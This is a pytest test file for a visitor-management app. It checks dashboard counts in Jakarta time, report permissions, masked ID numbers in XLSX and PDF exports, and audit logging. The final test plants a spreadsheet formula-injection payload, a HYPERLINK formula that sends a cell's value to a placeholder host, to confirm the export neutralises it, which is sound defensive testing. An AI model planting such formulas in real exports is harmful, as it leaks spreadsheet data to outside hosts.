from datetime import UTC, date, datetime

import pytest

from app.audit.models import AuditEvent
from app.core import clock
from app.visits.models import Attendance, VisitDevice
from tests.conftest import auth_header, make_user, make_visit

NOW = datetime(2026, 10, 28, 3, 0, tzinfo=UTC)  # 10:00 WIB


@pytest.fixture(autouse=True)
def fixed_now(monkeypatch):
    monkeypatch.setattr(clock, "now", lambda: NOW)


def checkin(db, visit, iso_in, iso_out=None):
    db.add(
        Attendance(
            visit_request_id=visit.id,
            checked_in_at=datetime.fromisoformat(iso_in),
            checked_out_at=datetime.fromisoformat(iso_out) if iso_out else None,
        )
    )
    db.flush()


def test_dashboard_counts_in_jakarta_time(client, db):
    make_visit(db, start_date=date(2026, 10, 28))  # pending
    inside = make_visit(db, start_date=date(2026, 10, 28), status="APPROVED")
    checkin(db, inside, "2026-10-28T01:00:00+00:00")
    left = make_visit(db, start_date=date(2026, 10, 27), status="APPROVED")
    checkin(db, left, "2026-10-26T17:30:00+00:00", "2026-10-27T05:00:00+00:00")  # 00:30 WIB on the 27th
    body = client.get("/api/v1/dashboard", headers=auth_header(make_user(db, "SECURITY"))).json()
    assert (body["pending"], body["inside"]) == (1, 1)
    assert body["expected_today"] == 1  # approved & valid today: `inside`
    by_day = {d["date"]: d["count"] for d in body["last7"]}
    assert by_day["2026-10-27"] == 1 and by_day["2026-10-28"] == 1 and len(body["last7"]) == 7
    assert body["month_visits"] == 2
    assert [v["status"] for v in body["pending_list"]] == ["PENDING"]


def test_report_filters_and_requires_permission(client, db):
    a = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    checkin(db, a, "2026-10-20T02:00:00+00:00", "2026-10-20T08:00:00+00:00")
    make_visit(db, start_date=date(2026, 9, 1), status="APPROVED")
    assert client.get("/api/v1/reports/visits", headers=auth_header(make_user(db, "SECURITY"))).status_code == 403
    h = auth_header(make_user(db, "SEKSI_PKL"))
    body = client.get("/api/v1/reports/visits", params={"from": "2026-10-01", "to": "2026-10-31"}, headers=h).json()
    assert body["total"] == 1
    row = body["items"][0]
    assert row["ticket_code"] == a.ticket_code and row["first_check_in"].startswith("2026-10-20T02:00")
    assert "•" in row["visitor_id_masked"]


def _sheet(content: bytes) -> list[list]:
    import io

    from openpyxl import load_workbook

    return [list(row) for row in load_workbook(io.BytesIO(content)).active.iter_rows(values_only=True)]


def test_xlsx_export_masked_and_audited(client, db):
    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    user = make_user(db, "SEKSI_PKL")
    r = client.get(
        "/api/v1/reports/visits.xlsx", params={"from": "2026-10-01", "to": "2026-10-31"}, headers=auth_header(user)
    )
    assert r.status_code == 200 and r.headers["content-type"].startswith("application/vnd.openxmlformats")
    rows = _sheet(r.content)
    assert rows[0][0] == "Tiket" and rows[1][0] == v.ticket_code
    assert "•" in rows[1][5]  # never the full NIK
    e = db.query(AuditEvent).filter_by(action="EXPORT", actor_user_id=user.id).one()
    assert e.detail["from"] == "2026-10-01" and e.detail["rows"] == 1


def test_device_form_pdf(client, db):
    h = auth_header(make_user(db, "SECURITY"))
    plain = make_visit(db)
    assert client.get(f"/api/v1/visits/{plain.id}/device-form.pdf", headers=h).status_code == 404
    v = make_visit(db, status="APPROVED")
    db.add(VisitDevice(visit_request_id=v.id, type="Laptop", brand="Dell", purpose="Konfigurasi"))
    db.flush()
    r = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=h)
    assert r.status_code == 200 and r.content.startswith(b"%PDF") and r.headers["content-type"] == "application/pdf"


def _pdf_text(content: bytes) -> str:
    """The page content streams (fpdf2 deflates them), enough to find plain words."""
    import re
    import zlib

    streams = re.findall(rb"stream\r?\n(.*?)\r?\nendstream", content, re.S)
    return b"".join(zlib.decompress(s) for s in streams if s[:1] == b"x").decode("latin-1")


def test_device_form_full_nik_only_with_reveal_permission_and_audited(client, db):
    from app.audit.models import AuditEvent
    from app.visitors.models import Visitor

    v = make_visit(db, status="APPROVED")
    for i in range(12):  # more devices than fit one page: nothing may be cut
        db.add(VisitDevice(visit_request_id=v.id, type=f"Laptop {i}", brand="Dell", purpose="Konfigurasi"))
    db.flush()
    nik = db.get(Visitor, v.visitor_id).id_number
    admin, guard = make_user(db, "SUPER_ADMIN"), make_user(db, "SECURITY")
    full = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=auth_header(admin)).content
    masked = client.get(f"/api/v1/visits/{v.id}/device-form.pdf", headers=auth_header(guard)).content
    assert nik in _pdf_text(full) and nik not in _pdf_text(masked)
    assert "Laptop 11" in _pdf_text(full) and "DISETUJUI" in _pdf_text(full)
    assert db.query(AuditEvent).filter_by(action="VIEW_ID", actor_user_id=admin.id).count() == 1
    assert db.query(AuditEvent).filter_by(action="VIEW_ID", actor_user_id=guard.id).count() == 0


def test_xlsx_neutralises_formulas_from_kiosk_input(client, db):
    from app.visitors.models import Visitor

    v = make_visit(db, start_date=date(2026, 10, 20), status="APPROVED")
    db.get(Visitor, v.visitor_id).name = '=HYPERLINK("http://x/?"&A2,"klik")'
    db.flush()
    r = client.get(
        "/api/v1/reports/visits.xlsx",
        params={"from": "2026-10-01", "to": "2026-10-31"},
        headers=auth_header(make_user(db, "SEKSI_PKL")),
    )
    assert _sheet(r.content)[1][4] == '\'=HYPERLINK("http://x/?"&A2,"klik")'  # text, never a live formula
